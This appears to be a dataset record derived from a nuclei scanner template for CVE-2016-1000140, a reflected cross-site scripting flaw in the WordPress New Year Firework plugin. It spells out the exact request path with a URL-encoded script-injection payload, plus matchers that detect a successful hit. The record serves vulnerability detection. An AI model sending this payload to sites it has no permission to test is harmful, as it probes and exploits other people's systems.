# Slot: aa51dcdb599accb3
## Domain
security/nuclei/medium

## Invariant
WordPress New Year Firework <=1.1.9 - Cross-Site Scripting

## Context
tags: cve2016, cve, wordpress, xss, wp-plugin, new-year-firework_project, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2016/CVE-2016-1000140.yaml

## Actions
- mimic:http_request method=GET paths=[]
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-content/plugins/new-year-firework/firework/index.php?text=%22%3E%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E']

## Gate
- word part=body values=['New Year Firework ='] cond=or
- word part=body values=['</script><script>alert(document.domain)</script>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
6vsG8hv39Az+AhAR/Bj89/kF9gERBQ7p8gz66v7MAff4/x0A/QfzFAsR9/wG+gT++vUQ8gkSAwkTBu8J+v69GQIIAO30+fT8FRASFAr4+/v9AQH6DAL+Dx//9uIZ/OP9GwHyf+v9+/MUBOzYAQUHARjk9uMA/f4TCvIS/fkRAxYSHwYFAQAGBf4HEwALBfb49RrkEPz6/Bns9fQM/PkCAw72/xf71xAN+vXz//nrBwMQEgUQ//TvGwn7AfoVEwTw5AgFHv0AE+MaAwkA+v8O+Qf76AAY+PwH8yIJDvgFAJbyAfbyAAXs8hcXD/jqDwUO2/0I+/ME7Af4HgAA9Qj9BNYG/QQK+gT+//zpEPf28fcHEQX9Fgnn7gX48AT17fMYAQzrIPjsIAMJCBHl//oIAvsQBgMT/PkW+/Lr8vIA9aH/Agjx8vvs6wP+C/0IBAQJAgYI//c4Gfry/Q4BCer7HP8H+AwFEvjwDv4BAu0DAwT4/QcAEQQPBO/1/AX+Bw74

## Metadata
- source: marked
- severity: medium
